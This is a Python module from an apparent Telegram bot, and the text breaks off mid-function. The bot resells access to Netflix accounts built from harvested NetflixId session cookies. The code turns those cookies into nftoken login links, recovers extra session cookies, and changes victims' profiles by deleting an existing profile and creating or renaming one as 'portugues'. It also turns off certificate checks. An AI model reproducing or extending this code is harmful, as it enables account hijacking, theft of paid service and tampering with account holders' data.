# handlers/netflix/cookie_engine.py

import os
import re
import json
import asyncio
import random
import shutil
import urllib.parse
import threading
import time
import urllib3
from pathlib import Path
from datetime import datetime, date, timedelta
from threading import Lock
from typing import Dict, List, Optional, Tuple, Any

import requests
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import ContextTypes
from urllib3.exceptions import InsecureRequestWarning

from .integration import UserManagerAdapter, AffiliateManagerAdapter
from handlers.admin.config_dynamic import get_netflix_prices
from database.history_manager import history_manager
from utils.notify import notify_link_generated

# ============ CONSTANTES ============
BASIC_PRICE = 0.25
STANDARD_PRICE = 0.50
PREMIUM_PRICE = 1.00
PREMIUM_BR_PRICE = 2.00
PREMIUM_EN_PRICE = 1.00
PREMIUM_ES_PRICE = 1.00
FREE_CREDITS_PER_DAY = 0.00
CREDITS_INTERVAL_DAYS = 30
REQUEST_TIMEOUT = 30
MAX_ATTEMPTS_PER_LINK = 15

# ============ CONFIGURAÇÃO PERFIL ============
NOME_PERFIL = "portugues"
AVATAR_KEY = "icon1"
IDIOMA_PERFIL = "pt-US"

HASH_ADD_PROFILE    = "cca89a76-1986-49a9-9c8f-afaa2c098ead"
HASH_REMOVE_PROFILE = "be35fe7f-2b59-4169-9c75-474474831d09"
HASH_SAVE_LANGUAGE  = "f56540ec-347c-406f-8685-4d79f5c25055"
HASH_UPDATE_PROFILE = "cfd14150-9a88-4075-8278-e9fb8ce4baa0"

BASE_DIR = Path(".")
COOKIE_DIR = BASE_DIR / "cookies"
INVALID_DIR = BASE_DIR / "cookies_invalidos"
REMOVED_DIR = BASE_DIR / "cookies_removidas"

# ============ ARQUIVOS SEPARADOS POR TELA ============
DATA_DIR = BASE_DIR / "data"
VALID_COOKIES_1T = DATA_DIR / "valid_cookies_1t.json"
VALID_COOKIES_2T = DATA_DIR / "valid_cookies_2t.json"
VALID_COOKIES_4T = DATA_DIR / "valid_cookies_4t.json"
VALID_COOKIES_4T_BR = DATA_DIR / "valid_cookies_4t_br.json"
INDEX_FILE = DATA_DIR / "rotator_indexes.json"

for d in [COOKIE_DIR, INVALID_DIR, REMOVED_DIR, DATA_DIR]:
    d.mkdir(parents=True, exist_ok=True)

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
urllib3.disable_warnings(category=InsecureRequestWarning)

_HTTP_POOL = urllib3.PoolManager(cert_reqs='CERT_NONE')

blocked_users_cache = set()

# ============ PLANOS CONFIG ============
PLAN_CONFIG = {
    'basic': {
        'name': 'Basic', 'price_key': 'basic', 'default_price': BASIC_PRICE,
        'plan_types': ['basic'], 'expected_plan': 'basic', 'commission_name': 'Basic',
        'max_streams': '1', 'history_plan': 'Basic', 'notify_plan': 'Basic',
        'notify_lang': 'EN', 'country_override': None, 'lang_override': None,
        'extra_validation': None, 'json_file': VALID_COOKIES_1T
    },
    'standard': {
        'name': 'Standard', 'price_key': 'standard', 'default_price': STANDARD_PRICE,
        'plan_types': ['standard'], 'expected_plan': 'standard', 'commission_name': 'Standard',
        'max_streams': '2', 'history_plan': 'Standard', 'notify_plan': 'Standard',
        'notify_lang': 'EN', 'country_override': None, 'lang_override': None,
        'extra_validation': None, 'json_file': VALID_COOKIES_2T
    },
    'premium': {
        'name': 'Premium', 'price_key': 'premium', 'default_price': PREMIUM_PRICE,
        'plan_types': ['premium'], 'expected_plan': 'premium', 'commission_name': 'Premium',
        'max_streams': '4', 'history_plan': 'Premium', 'notify_plan': 'Premium',
        'notify_lang': 'EN', 'country_override': None, 'lang_override': None,
        'extra_validation': None, 'json_file': VALID_COOKIES_4T
    },
    'premium_br': {
        'name': 'Premium PT', 'price_key': 'premium_br', 'default_price': PREMIUM_BR_PRICE,
        'plan_types': ['premium'], 'expected_plan': 'premium_br', 'commission_name': 'Premium PT',
        'max_streams': '4_br', 'history_plan': 'Premium PT', 'notify_plan': 'Premium PT',
        'notify_lang': 'PT', 'country_override': None, 'lang_override': 'pt',
        'extra_validation': lambda acc_info: (acc_info.get('locale_primary', '') == 'pt'),
        'json_file': VALID_COOKIES_4T_BR
    },
    'premium_en': {
        'name': 'Premium EN', 'price_key': 'premium_en', 'default_price': PREMIUM_EN_PRICE,
        'plan_types': ['premium'], 'expected_plan': 'premium_en', 'commission_name': 'Premium EN',
        'max_streams': '4', 'history_plan': 'Premium EN', 'notify_plan': 'Premium EN',
        'notify_lang': 'EN', 'country_override': None, 'lang_override': 'en',
        'extra_validation': lambda acc_info: acc_info.get('locale_primary', '') == 'en',
        'json_file': VALID_COOKIES_4T
    },
    'premium_es': {
        'name': 'Premium ES', 'price_key': 'premium_es', 'default_price': PREMIUM_ES_PRICE,
        'plan_types': ['premium'], 'expected_plan': 'premium_es', 'commission_name': 'Premium ES',
        'max_streams': '4', 'history_plan': 'Premium ES', 'notify_plan': 'Premium ES',
        'notify_lang': 'ES', 'country_override': None, 'lang_override': 'es',
        'extra_validation': lambda acc_info: acc_info.get('locale_primary', '') == 'es',
        'json_file': VALID_COOKIES_4T
    }
}

# ============ FUNÇÕES DE GERENCIAMENTO DE ÍNDICES ============

def load_rotator_indexes():
    try:
        if INDEX_FILE.exists():
            with open(INDEX_FILE, 'r', encoding='utf-8') as f:
                data = json.load(f)
                return data.get('indexes', {})
    except Exception as e:
        safe_print(f"Erro ao carregar índices: {e}")
    return {}

def save_rotator_indexes(indexes):
    try:
        with open(INDEX_FILE, 'w', encoding='utf-8') as f:
            json.dump({'indexes': indexes, 'last_update': datetime.now().isoformat()}, f, indent=2, ensure_ascii=False)
    except Exception as e:
        safe_print(f"Erro ao salvar índices: {e}")

def set_rotator_index(stream_type, new_index):
    global cookie_rotator
    if not cookie_rotator:
        safe_print("❌ CookieRotator não inicializado")
        return False
    stream = str(stream_type)
    if stream not in ['1', '2', '4', '4_br']:
        safe_print(f"❌ Tipo inválido: {stream}. Use '1', '2', '4' ou '4_br'")
        return False
    indexes = load_rotator_indexes()
    cookies = cookie_rotator.cookies_cache.get(stream, [])
    if new_index < 0 or new_index >= len(cookies):
        safe_print(f"❌ Índice {new_index} inválido. Total de contas: {len(cookies)}")
        return False
    indexes[stream] = new_index
    save_rotator_indexes(indexes)
    cookie_rotator.current_indexes[stream] = new_index
    safe_print(f"✅ Índice ajustado: {stream} tela -> posição {new_index}")
    return True

def get_rotator_index(stream_type):
    indexes = load_rotator_indexes()
    return indexes.get(str(stream_type), 0)

def get_rotator_indexes():
    return load_rotator_indexes()

def show_rotator_status():
    global cookie_rotator
    if not cookie_rotator:
        safe_print("❌ CookieRotator não inicializado")
        return
    indexes = load_rotator_indexes()
    stats = cookie_rotator.get_stats()
    safe_print("\n" + "="*50)
    safe_print("📊 STATUS DO ROTATOR")
    safe_print("="*50)
    for stream in ['1', '2', '4', '4_br']:
        total = stats['by_stream'].get(stream, 0)
        current_idx = indexes.get(stream, 0)
        used = stats['used'].get(stream, 0)
        plan_names = {'1': 'Basic (1 tela)', '2': 'Standard (2 telas)', '4': 'Premium (4 telas)', '4_br': 'Premium PT (4 telas PT)'}
        plan_name = plan_names.get(stream, f'{stream} tela')
        pct = (current_idx / total * 100) if total > 0 else 0
        safe_print(f"\n📱 {plan_name}:")
        safe_print(f"   └─ Total: {total} contas")
        safe_print(f"   └─ Posição atual: {current_idx} ({current_idx + 1}ª conta)")
        safe_print(f"   └─ Progresso: {pct:.1f}%")
        safe_print(f"   └─ Usadas: {used}")
    safe_print("\n" + "="*50)
    safe_print(f"💡 Para ajustar um índice, use: set_rotator_index('tela', novo_indice)")

def advance_index(stream_type, steps=1):
    global cookie_rotator
    if not cookie_rotator:
        safe_print("❌ CookieRotator não inicializado")
        return -1
    stream = str(stream_type)
    if stream not in ['1', '2', '4', '4_br']:
        safe_print(f"❌ Tipo inválido: {stream}")
        return -1
    indexes = load_rotator_indexes()
    current = indexes.get(stream, 0)
    cookies = cookie_rotator.cookies_cache.get(stream, [])
    if not cookies:
        safe_print(f"❌ Nenhuma conta para {stream} tela")
        return -1
    new_index = (current + steps) % len(cookies)
    if new_index < 0:
        new_index = len(cookies) + new_index
    set_rotator_index(stream, new_index)
    return new_index

# ============ FUNÇÕES UTILITÁRIAS ============

def clean_text(text):
    if not text:
        return text
    if isinstance(text, str):
        return ''.join(ch for ch in text if ord(ch) < 0x10000)
    return text

def decode_unicode_escapes(text):
    if not text:
        return text
    try:
        return text.encode('latin1').decode('unicode_escape')
    except:
        return text

def get_primary_language(locale):
    if not locale or locale == 'N/A':
        return None
    return locale.split('-')[0].lower()

def safe_print(text):
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")

def get_country_name(country_code):
    countries = {
        'BR': '🇧🇷 Brasil', 'US': '🇺🇸 Estados Unidos', 'PT': '🇵🇹 Portugal',
        'ES': '🇪🇸 Espanha', 'FR': '🇫🇷 França', 'DE': '🇩🇪 Alemanha',
        'GB': '🇬🇧 Reino Unido', 'CA': '🇨🇦 Canadá', 'MX': '🇲🇽 México',
        'AR': '🇦🇷 Argentina', 'CL': '🇨🇱 Chile', 'CO': '🇨🇴 Colômbia',
        'PE': '🇵🇪 Peru', 'PL': '🇵🇱 Polônia', 'TR': '🇹🇷 Turquia',
        'IN': '🇮🇳 Índia', 'JP': '🇯🇵 Japão', 'KR': '🇰🇷 Coreia',
        'AU': '🇦🇺 Austrália', 'NL': '🇳🇱 Holanda', 'BE': '🇧🇪 Bélgica',
        'CH': '🇨🇭 Suíça', 'SE': '🇸🇪 Suécia', 'NO': '🇳🇴 Noruega',
        'DK': '🇩🇰 Dinamarca', 'FI': '🇫🇮 Finlândia', 'RU': '🇷🇺 Rússia',
        'ZA': '🇿🇦 África do Sul', 'EG': '🇪🇬 Egito', 'SA': '🇸🇦 Arábia Saudita',
        'AE': '🇦🇪 Emirados Árabes', 'SG': '🇸🇬 Singapura', 'MY': '🇲🇾 Malásia',
        'ID': '🇮🇩 Indonésia', 'PH': '🇵🇭 Filipinas', 'VN': '🇻🇳 Vietnã',
        'TH': '🇹🇭 Tailândia', 'IT': '🇮🇹 Itália'
    }
    return countries.get(country_code, f'🌍 {country_code}')

def extract_netflix_id_from_content(cookie_content):
    if not cookie_content:
        return None
    match = re.search(r'NetflixId=([^;\s\n]+)', cookie_content)
    if match:
        return match.group(1)
    return None

def parse_netscape_cookie_file(content):
    lines = content.splitlines()
    for line in lines:
        line = line.strip()
        if not line or line.startswith('#'):
            continue
        parts = line.split('\t')
        if len(parts) >= 7 and parts[5] == 'NetflixId':
            value = parts[6]
            try:
                value = urllib.parse.unquote(value)
            except:
                pass
            return f"NetflixId={value}"
    return None

def extract_netflix_cookie(content):
    match = re.search(r'NetflixId\s*=\s*([^;\s\n]+)', content)
    if match:
        cookie_value = match.group(1).strip()
        cookie_value = re.sub(r'[.,;:!?]$', '', cookie_value)
        if cookie_value:
            return f"NetflixId={cookie_value}"
    match = re.search(r'COOKIE\s*=\s*NetflixId=([^;\s\n]+)', content)
    if match:
        cookie_value = match.group(1).strip()
        cookie_value = re.sub(r'[.,;:!?]$', '', cookie_value)
        if cookie_value:
            return f"NetflixId={cookie_value}"
    netscape_result = parse_netscape_cookie_file(content)
    if netscape_result:
        return netscape_result
    cleaned = re.sub(r'^[•\-*\s]+', '', content)
    patterns = [r'NetflixId=([^;\s\n]+)', r'NetflixId=([^\s]+)', r'NetflixId=([^;]+)']
    for pattern in patterns:
        match = re.search(pattern, cleaned)
        if match:
            cookie_value = match.group(1).strip()
            cookie_value = re.sub(r'[.,;:!?]$', '', cookie_value)
            if cookie_value:
                return f"NetflixId={cookie_value}"
    return None

def extract_all_cookies_from_text(content):
    results = []
    for raw_line in content.splitlines():
        line = raw_line.strip()
        if not line or line.startswith('#'):
            continue
        parts = line.split('\t')
        if len(parts) >= 7 and parts[5] == 'NetflixId':
            netflix_value = parts[6].strip().rstrip('.,;:!?')
            if netflix_value:
                start = max(0, raw_line.find('NetflixId') - 300)
                prefix = content[start:content.find(raw_line)]
                secure_match = re.search(r'SecureNetflixId\s*=\s*([^\s\t\n\r]+)', prefix)
                if secure_match:
                    secure_value = secure_match.group(1).rstrip('.,;:!?')
                    results.append(f"SecureNetflixId={secure_value}\nNetflixId={netflix_value}")
                else:
                    results.append(f"NetflixId={netflix_value}")
    if results:
        seen = set()
        unique = []
        for r in results:
            if r not in seen:
                seen.add(r)
                unique.append(r)
        return unique
    netflix_matches = re.finditer(r'NetflixId\s*=\s*([^\s\t\n\r]+)', content)
    for match in netflix_matches:
        netflix_value = match.group(1).rstrip('.,;:!?')
        start = max(0, match.start() - 300)
        prefix = content[start:match.start()]
        secure_match = re.search(r'SecureNetflixId\s*=\s*([^\s\t\n\r]+)', prefix)
        if secure_match:
            secure_value = secure_match.group(1).rstrip('.,;:!?')
            results.append(f"SecureNetflixId={secure_value}\nNetflixId={netflix_value}")
        else:
            results.append(f"NetflixId={netflix_value}")
    return results

# ============ NETFLIX API ============

API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
QUERY_PARAMS = {
    "appVersion": "15.48.1", "config": '{"gamesInTrailersEnabled":"false"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone", "iosVersion": "15.8.5", "isTablet": "false", "languages": "en-US",
    "locale": "en-US", "maxDeviceWidth": "375", "model": "saget", "modelType": "IPHONE8-1",
    "odpAware": "true", "path": '["account","token","default"]', "pathFormat": "graph",
    "pixelDensity": "2.0", "progressive": "false", "responseFormat": "json",
}

BASE_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.client.type": "argo",
    "accept-language": "en-US;q=1",
}

REQUIRED_COOKIE = "NetflixId"

def parse_netscape_cookie_line(line):
    parts = line.strip().split("\t")
    if len(parts) >= 7:
        return {parts[5]: parts[6]}
    return {}

def extract_cookie_dict(text):
    cookie_dict = {}
    for raw_line in text.splitlines():
        line = raw_line.strip()
        if not line or line.startswith("#"):
            continue
        cookie_dict.update(parse_netscape_cookie_line(line))
    try:
        data = json.loads(text)
    except:
        data = None
    if isinstance(data, list):
        for cookie in data:
            name = cookie.get("name")
            value = cookie.get("value")
            if name in ("NetflixId", "SecureNetflixId") and isinstance(value, str):
                cookie_dict[name] = value
    elif isinstance(data, dict):
        for key in ("NetflixId", "SecureNetflixId"):
            value = data.get(key)
            if isinstance(value, str):
                cookie_dict[key] = value
    for key in ("NetflixId", "SecureNetflixId"):
        if key in cookie_dict:
            continue
        match = re.search(rf"(?<!\w){re.escape(key)}=([^;,\s]+)", text)
        if match:
            cookie_dict[key] = match.group(1)
    return cookie_dict

def fetch_nftoken(cookie_dict):
    netflix_id = cookie_dict.get(REQUIRED_COOKIE)
    if not netflix_id:
        raise ValueError("NetflixId nao encontrado")
    headers = dict(BASE_HEADERS)
    cookie_parts = []
    if cookie_dict.get("SecureNetflixId"):
        cookie_parts.append(f"SecureNetflixId={cookie_dict['SecureNetflixId']}")
    cookie_parts.append(f"NetflixId={netflix_id}")
    headers["Cookie"] = "; ".join(cookie_parts)
    response = requests.get(API_URL, params=QUERY_PARAMS, headers=headers, timeout=REQUEST_TIMEOUT, verify=False)
    response.raise_for_status()
    data = response.json()
    token_data = (((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
    token = token_data.get("token")
    expires = token_data.get("expires")
    if not token:
        raise ValueError("Token nao encontrado na resposta")
    if isinstance(expires, int) and len(str(expires)) == 13:
        expires //= 1000
    return token, expires

def format_expiry(expires):
    if not isinstance(expires, (int, float)):
        return "Desconhecido"
    try:
        return datetime.fromtimestamp(expires).strftime("%d/%m/%Y %H:%M:%S")
    except:
        return str(expires)

def generate_nftoken_link(cookie_content):
    try:
        cookie_dict = extract_cookie_dict(cookie_content)
        if not cookie_dict:
            return None, "Invalido"
        token, expires = fetch_nftoken(cookie_dict)
        link = f"https://netflix.com/unsupported?nftoken={token}"
        expiry_str = format_expiry(expires)
        return {'link': link, 'expires': expiry_str, 'token': token}, None
    except Exception as e:
        return None, str(e)

def get_realistic_headers():
    return {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
        'Accept-Language': 'pt-BR,pt;q=0.9',
        'Accept': 'text/html',
        'Connection': 'keep-alive',
    }

# ============ RECUPERAR SecureNetflixId ============

def _recuperar_cookie_completo(cookies):
    netflix_id = cookies.get("NetflixId")
    if not netflix_id:
        return None

    h = dict(BASE_HEADERS)
    h["Cookie"] = f"NetflixId={netflix_id}"

    try:
        resp = _HTTP_POOL.request("GET", API_URL, fields=QUERY_PARAMS, headers=h,
                                  timeout=REQUEST_TIMEOUT, retries=False)
        d = json.loads(resp.data)
        td = (((d.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {}
        nftoken = td.get("token")
        if not nftoken:
            return None
    except Exception:
        return None

    headers = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
        "Cookie": f"NetflixId={netflix_id}",
    }
    try:
        r = _HTTP_POOL.request("GET", "https://www.netflix.com/account",
                               headers=headers, timeout=REQUEST_TIMEOUT,
                               redirect=True, retries=False)
    except Exception:
        return None

    cookies_novos = {}
    all_headers = []
    raw = r.headers
    if hasattr(raw, "getlist"):
        all_headers = raw.getlist("Set-Cookie")
    elif hasattr(raw, "get_all"):
        all_headers = raw.get_all("Set-Cookie") or []
    else:
        v = raw.get("Set-Cookie")
        if v:
            all_headers = [v]

    for sc in all_headers:
        m = re.match(r"^([^=]+)=([^;]+)", sc)
        if m:
            cookies_novos[m.group(1).strip()] = m.group(2).strip()

    if "SecureNetflixId" not in cookies_novos:
        return None

    cookie_final = {
        "NetflixId": cookies_novos.get("NetflixId", netflix_id),
        "SecureNetflixId": cookies_novos["SecureNetflixId"],
    }
    for k in ("nfvdid", "gsid", "flwssn", "OptanonConsent"):
        if k in cookies_novos:
            cookie_final[k] = cookies_novos[k]

    return cookie_final

# ============ PERFIL NETFLIX ============

def _perfil_ck(cookies):
    return {k: v for k, v in cookies.items()
            if k in ("NetflixId", "SecureNetflixId", "nfvdid", "OptanonConsent")}

def _perfil_hdr(op, referer=None):
    return {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36",
        "Accept": "*/*",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
        "Content-Type": "application/json",
        "Origin": "https://www.netflix.com",
        "Referer": referer or "https://www.netflix.com/account/profiles",
        "X-Netflix.Context.App-Version": "v7c4a1e68",
        "X-Netflix.Context.Form-Factor": "phone",
        "X-Netflix.Context.Locales": "pt-BR",
        "X-Netflix.Context.Operation-Name": op,
        "X-Netflix.Request.Attempt": "1",
    }

def _perfil_listar_guids(cookies):
    h = {
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Mobile Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "pt-BR,pt;q=0.9,en;q=0.8",
    }
    try:
        r = requests.get("https://www.netflix.com/account/profiles",
                         headers=h, cookies=_perfil_ck(cookies),
                         timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        safe_print(f"⚠️ _perfil_listar_guids erro: {e}")
        return []
    if r.status_code != 200:
        safe_print(f"⚠️ _perfil_listar_guids HTTP {r.status_code}")
        return []
    m = re.search(r'"showPrivacyAndDataSettings"\s*:\s*\{[^}]*"value"\s*:\s*\[([^\]]+)\]', r.text)
    if not m:
        safe_print(f"⚠️ _perfil_listar_guids: não achou showPrivacyAndDataSettings")
        return []
    return re.findall(r'"([A-Z0-9]{26})"', m.group(1))

def _perfil_add(cookies, nome=NOME_PERFIL, avatar=AVATAR_KEY):
    payload = {
        "operationName": "AddProfile",
        "extensions": {"persistedQuery": {"id": HASH_ADD_PROFILE, "version": 102}},
        "variables": {"name": nome, "avatarKey": avatar, "isKids": False},
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("AddProfile"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"
    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"
    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]
    if not isinstance(data, dict):
        return False, "Resposta não é dict"
    if "errors" in data and data["errors"]:
        return False, data["errors"]
    inner = data.get("data")
    if not isinstance(inner, dict):
        return False, f"data inválido: {data}"
    profile_data = inner.get("addProfile")
    if not isinstance(profile_data, dict):
        return False, f"addProfile inválido: {inner}"
    errors = profile_data.get("errors")
    if errors:
        return False, errors
    return True, data

def _perfil_remove(cookies, guid):
    payload = {
        "operationName": "RemoveProfile",
        "extensions": {"persistedQuery": {"id": HASH_REMOVE_PROFILE, "version": 102}},
        "variables": {"id": guid},
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("RemoveProfile"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"
    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"
    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]
    if not isinstance(data, dict):
        return False, "Resposta não é dict"
    if "errors" in data and data["errors"]:
        return False, data["errors"]
    inner = data.get("data")
    if not isinstance(inner, dict):
        return False, f"data inválido: {data}"
    profile_data = inner.get("removeProfile")
    if isinstance(profile_data, dict):
        errors = profile_data.get("errors")
        if errors:
            return False, errors
    return True, data

def _perfil_set_lang(cookies, guid, primary=IDIOMA_PERFIL, secondary=None):
    if secondary is None:
        secondary = ["en-US"]
    payload = {
        "operationName": "LanguageSettingsTemplateSaveLanguages",
        "extensions": {"persistedQuery": {"id": HASH_SAVE_LANGUAGE, "version": 102}},
        "variables": {
            "primaryLanguage": primary,
            "secondaryLanguages": secondary,
            "profileGuid": guid,
        },
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("LanguageSettingsTemplateSaveLanguages",
                                              referer=f"https://www.netflix.com/settings/language/{guid}"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"
    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"
    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]
    if not isinstance(data, dict):
        return False, "Resposta não é dict"
    if "errors" in data and data["errors"]:
        return False, data["errors"]
    inner = data.get("data")
    if not isinstance(inner, dict):
        return False, f"data inválido: {data}"
    return True, data

def _perfil_rename(cookies, guid, novo_nome, gender="UNSPECIFIED"):
    """Renomeia um perfil existente via updateProfileInfo."""
    payload = {
        "operationName": "updateProfileInfo",
        "extensions": {"persistedQuery": {"id": HASH_UPDATE_PROFILE, "version": 102}},
        "variables": {
            "id": guid,
            "name": novo_nome,
            "gender": gender,
        },
    }
    try:
        r = requests.post("https://www.netflix.com/graphql",
                          headers=_perfil_hdr("updateProfileInfo",
                                              referer=f"https://www.netflix.com/settings/profile/{guid}"),
                          cookies=_perfil_ck(cookies), json=payload,
                          timeout=REQUEST_TIMEOUT, verify=False)
    except Exception as e:
        return False, f"Erro de rede: {e}"
    if r.status_code != 200:
        return False, f"HTTP {r.status_code}"
    try:
        data = r.json()
    except Exception:
        return False, r.text[:200]
    if not isinstance(data, dict):
        return False, "Resposta não é dict"
    if "errors" in data and data["errors"]:
        return False, data["errors"]
    inner = data.get("data")
    if isinstance(inner, dict):
        pd = inner.get("updateProfileInfo")
        if isinstance(pd, dict):
            errs = pd.get("errors")
            if errs:
                return False, errs
    return True, data

def criar_ou_atualizar_perfil(cookies):
    """
    Fluxo:
      0. 🔥 RECUPERA SecureNetflixId (se não tiver)
      1. Lista perfis
      2. Se >= 5: exclui 5º → se falhar, tenta excluir 4º
      3. Tenta CRIAR "S A"
         ✅ sucesso → troca idioma → retorna "criado"
         ❌ falha   → tenta RENOMEAR o último pra "S A"
            ✅ sucesso → troca idioma → retorna "renomeado"
            ❌ falha   → troca idioma do último → retorna "idioma_atualizado_ultimo"
    """

    # ============ PASSO 0: Recupera SecureNetflixId ============
    if "SecureNetflixId" not in cookies:
        safe_print(f"🔑 Recuperando SecureNetflixId...")
        cookies_completos = _recuperar_cookie_completo(cookies)
        if cookies_completos:
            safe_print(f"   ✅ Recuperado: {list(cookies_completos.keys())}")
            cookies = cookies_completos
        else:
            safe_print(f"   ⚠️ Não conseguiu recuperar — vai tentar mesmo assim")
    else:
        safe_print(f"🔑 Cookie já tem SecureNetflixId")

    # ============ PASSO 1: Lista ============
    guids = _perfil_listar_guids(cookies)
    if not guids:
        return False, "Nenhum perfil encontrado"

    guids_antes = list(guids)
    total_antes = len(guids_antes)
    ultimo = guids_antes[-1]
    quarto = guids_antes[-2] if total_antes >= 2 else ultimo

    safe_print(f"\n📊 Perfis encontrados: {total_antes}")
    for i, g in enumerate(guids_antes):
        safe_print(f"   [{i}] {g}")

    # ============ PASSO 2: Se >= 5, exclui 5º → 4º ============
    if total_antes >= 5:
        safe_print(f"\n🗑️  Tem {total_antes} perfis (>= 5). Tentando excluir o 5º ({ultimo})...")
        ok_rm5, err_rm5 = _perfil_remove(cookies, ultimo)

        if ok_rm5:
            safe_print(f"   ✅ Excluído 5º")
            guids_antes.remove(ultimo)
            time.sleep(3)
        else:
            safe_print(f"   ❌ Falha ao excluir o 5º: {err_rm5}")
            safe_print(f"   🔄 Tentando excluir o 4º ({quarto})...")
            ok_rm4, err_rm4 = _perfil_remove(cookies, quarto)
            if ok_rm4:
                safe_print(f"   ✅ Excluído 4º")
                guids_antes.remove(quarto)
                time.sleep(3)
            else:
                safe_print(f"   ❌ Falha ao excluir o 4º também: {err_rm4}")

    # ============ PASSO 3: Tenta CRIAR ============
    safe_print(f"\n➕ Tentando criar perfil '{NOME_PERFIL}' (avatar={AVATAR_KEY})...")
    ok_add, data_add = _perfil_add(cookies, NOME_PERFIL)

    if ok_add:
        safe_print(f"   ✅ Criado com sucesso")
        time.sleep(2)
        novos = _perfil_listar_guids(cookies)
        novo_guid = next((g for g in novos if g not in set(guids_antes)), None)
        if not novo_guid:
            novo_guid = novos[-1] if novos else None

        if novo_guid:
            safe_print(f"   🆕 GUID: {novo_guid}")
            safe_print(f"\n🌐 Trocando idioma do novo pra {IDIOMA_PERFIL}...")
            ok_lang, err_lang = _perfil_set_lang(cookies, novo_guid, IDIOMA_PERFIL)
            if ok_lang:
                safe_print(f"   ✅ Idioma alterado")
                return True, {
                    "acao": "criado",
                    "guid": novo_guid,
                    "nome": NOME_PERFIL,
                    "total": len(novos),
                    "idioma_ok": True,
                }
            else:
                safe_print(f"   ⚠️ Idioma falhou: {err_lang}")
                return True, {
                    "acao": "criado",
                    "guid": novo_guid,
                    "nome": NOME_PERFIL,
                    "total": len(novos),
                    "idioma_ok": False,
                }
        return True, {"acao": "criado", "guid": None, "nome": NOME_PERFIL, "total": len(novos), "idioma_ok": False}

    safe_print(f"   ❌ Falha ao criar: {data_add}")

    # ============ PASSO 4: Fallback → RENOMEAR ============
    alvo_rename = guids_antes[-1] if guids_antes else ultimo
    safe_print(f"\n✏️  Fallback: tentando RENOMEAR o último perfil ({alvo_rename}) pra '{NOME_PERFIL}'...")

    ok_rename, err_rename = _perfil_rename(cookies, alvo_rename, NOME_PERFIL)

    if ok_rename:
        safe_print(f"   ✅ Renomeado com sucesso")

        safe_print(f"\n🌐 Trocando idioma do perfil pra {IDIOMA_PERFIL}...")
        ok_lang, err_lang = _perfil_set_lang(cookies, alvo_rename, IDIOMA_PERFIL)
        if ok_lang:
            safe_print(f"   ✅ Idioma alterado")
            return True, {
                "acao": "renomeado",
                "guid": alvo_rename,
                "nome": NOME_PERFIL,
                "total": len(guids_antes),
                "idioma_ok": True,
            }
        else:
            safe_print(f"   ⚠️ Idioma falhou: {err_lang}")
            return True, {
                "acao": "renomeado",
                "guid": alvo_rename,
                "nome": NOME_PERFIL,
                "total": len(guids_antes),
                "idioma_ok": False,
            }

    safe_print(f"   ❌ Falha ao renomear: {err_rename}")

    # ============ PASSO 5: Último fallback → só idioma ============
    safe_print(f"\n🌐 Último fallback: trocando idioma do último perfil ({alvo_rename})...")
    ok_lang, err_lang = _perfil_set_lang(cookies, alvo_rename, IDIOMA_PERFIL)
    if ok_lang:
        safe_print(f"   ✅ Idioma alterado")
        return True, {
            "acao": "idioma_atualizado_ultimo",
            "guid": alvo_rename,
            "nome": "desconhecido",
            "total": len(guids_antes),
            "idioma_ok": True,
        }
    else:
        safe_print(f"   ⚠️ Falha: {err_lang}")
        return False, "Todos os métodos falharam"

# ============ FUNÇÃO QUE CLASSIFICA PLANO POR TELAS ============

def get_plan_type_by_streams(max_streams, locale_primary='', country_code=''):
    if max_streams == '1':
        return 'basic'
